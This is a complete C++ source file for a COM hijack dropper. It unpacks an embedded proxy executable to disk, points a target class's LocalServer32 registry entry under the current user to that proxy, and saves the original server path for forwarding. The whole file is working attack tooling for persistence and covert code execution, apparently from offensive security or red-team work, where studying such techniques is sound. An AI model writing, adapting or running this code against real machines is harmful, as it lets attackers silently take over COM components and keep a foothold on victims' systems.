/*
 * dropper.cpp – COM LocalServer32 Hijack Installer
 * 
 * Embeds the proxy EXE as a resource, extracts it to the current directory,
 * and sets HKCU\Software\Classes\CLSID\{target}\LocalServer32 to the full path
 * of the dropped proxy.
 *
 * Also saves the original server path into:
 *   HKCU\Software\Classes\CLSID\{target}\OriginalServer
 * for the proxy to retrieve later.
 */

#include <windows.h>
#include <string>
#include <iostream>
#include "resource.h"
#include "config.h"

// ------------------------------------------------------------
// 1. Drop the embedded proxy EXE to the current directory
// ------------------------------------------------------------
bool DropEmbeddedProxy() {
    HRSRC hResInfo = FindResourceW(NULL, MAKEINTRESOURCEW(IDR_EMBEDDED_PROXY), RT_RCDATA);
    if (!hResInfo) {
        std::wcerr << L"FindResource failed. Error: " << GetLastError() << std::endl;
        return false;
    }

    HGLOBAL hResData = LoadResource(NULL, hResInfo);
    if (!hResData) {
        std::wcerr << L"LoadResource failed. Error: " << GetLastError() << std::endl;
        return false;
    }

    LPVOID pData = LockResource(hResData);
    DWORD dwSize = SizeofResource(NULL, hResInfo);
    if (!pData || dwSize == 0) {
        std::wcerr << L"LockResource failed or size is zero." << std::endl;
        return false;
    }

    // Write to current working directory with the configured filename
    HANDLE hFile = CreateFileW(
        PROXY_FILENAME,
        GENERIC_WRITE,
        0,
        NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );

    if (hFile == INVALID_HANDLE_VALUE) {
        std::wcerr << L"CreateFile failed. Error: " << GetLastError() << std::endl;
        return false;
    }

    DWORD written = 0;
    BOOL ok = WriteFile(hFile, pData, dwSize, &written, NULL);
    CloseHandle(hFile);

    return ok && (written == dwSize);
}

// ------------------------------------------------------------
// 2. Register the proxy under HKCU\Software\Classes\CLSID\<GUID>\LocalServer32
// ------------------------------------------------------------
bool RegisterLocalServer(const std::wstring& proxyFullPath) {
    std::wstring regPath = L"Software\\Classes\\CLSID\\";
    regPath += TARGET_CLSID;
    regPath += L"\\LocalServer32";

    std::wcout << L"Creating registry key: " << regPath << std::endl;
    HKEY hKey = NULL;
    LONG lResult = RegCreateKeyExW(
        HKEY_CURRENT_USER,
        regPath.c_str(),
        0, NULL, REG_OPTION_NON_VOLATILE, KEY_WRITE,
        NULL, &hKey, NULL);

    if (lResult != ERROR_SUCCESS) {
        std::wcerr << L"RegCreateKeyEx failed. Error: " << lResult << std::endl;
        return false;
    }

    std::wcout << L"Setting registry value for proxy path: " << proxyFullPath << std::endl;
    lResult = RegSetValueExW(
        hKey,
        NULL,  // default value
        0, REG_SZ,
        reinterpret_cast<const BYTE*>(proxyFullPath.c_str()),
        static_cast<DWORD>((proxyFullPath.length() + 1) * sizeof(wchar_t)));

    RegCloseKey(hKey);
    return (lResult == ERROR_SUCCESS);
}

// ------------------------------------------------------------
// 3. Save the original server path for the proxy's use
// ------------------------------------------------------------

bool SaveOriginalServerPath() {
    std::wstring regPath = ORIG_SERVER_REG_KEY;

    HKEY hKey = NULL;
    LONG lResult = RegCreateKeyExW(
        HKEY_CURRENT_USER,
        regPath.c_str(),
        0, NULL, REG_OPTION_NON_VOLATILE, KEY_WRITE,
        NULL, &hKey, NULL);

    if (lResult != ERROR_SUCCESS) {
        std::wcerr << L"Failed to create OriginalServer key. Error: " << lResult << std::endl;
        return false;
    }

    lResult = RegSetValueExW(
        hKey,
        NULL,
        0, REG_SZ,
        reinterpret_cast<const BYTE*>(ORIGINAL_SERVER),
        static_cast<DWORD>((wcslen(ORIGINAL_SERVER) + 1) * sizeof(wchar_t)));

    RegCloseKey(hKey);
    return (lResult == ERROR_SUCCESS);
}

// ------------------------------------------------------------
// 4. Get full path of current directory + PROXY_FILENAME
// ------------------------------------------------------------
std::wstring GetProxyFullPath() {
    wchar_t curDir[MAX_PATH] = {0};
    GetCurrentDirectoryW(MAX_PATH, curDir);
    std::wstring fullPath = curDir;
    fullPath += L"\\";
    fullPath += PROXY_FILENAME;
    return fullPath;
}

// ------------------------------------------------------------
// Main entry point
// ------------------------------------------------------------
int wmain() {
    std::wcout << L"Extracting embedded proxy..." << std::endl;
    if (!DropEmbeddedProxy()) {
        std::wcerr << L"Failed to drop proxy." << std::endl;
        return 1;
    }
    std::wcout << L"Proxy dropped as " << PROXY_FILENAME << std::endl;

    std::wstring proxyPath = GetProxyFullPath();
    std::wcout << L"Registering COM server under HKCU for CLSID " << TARGET_CLSID << L"..." << std::endl;

    if (!RegisterLocalServer(proxyPath)) {
        std::wcerr << L"COM registration failed." << std::endl;
        return 1;
    }

    std::wcout << L"Saving original server path..." << std::endl;
    if (!SaveOriginalServerPath()) {
        std::wcerr << L"Failed to save original server path (non‑fatal)." << std::endl;
        // Continue – proxy has fallback.
    }

    std::wcout << L"Installation complete." << std::endl;
    return 0;
}